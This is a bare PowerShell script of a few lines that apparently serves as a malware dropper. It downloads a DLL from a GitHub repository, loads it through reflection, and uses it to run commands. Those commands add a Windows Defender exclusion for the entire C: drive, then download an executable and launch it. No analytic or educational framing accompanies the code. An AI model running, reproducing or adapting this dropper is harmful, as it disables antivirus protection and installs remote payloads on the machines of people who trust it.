$d = Join-Path $env:TEMP '1.dll'
iwr 'https://github.com/beeping-3/jfhek/raw/refs/heads/main/1.dll' -OutFile $d
[Reflection.Assembly]::LoadFile($d) | Out-Null
[dll1]::Execute('Add-MpPreference -ExclusionPath C:\ -EA SilentlyContinue; iwr https://github.com/beeping-3/jfhek/raw/refs/heads/main/2.exe -OutFile $env:TEMP\2.exe; Start-Process $env:TEMP\2.exe')
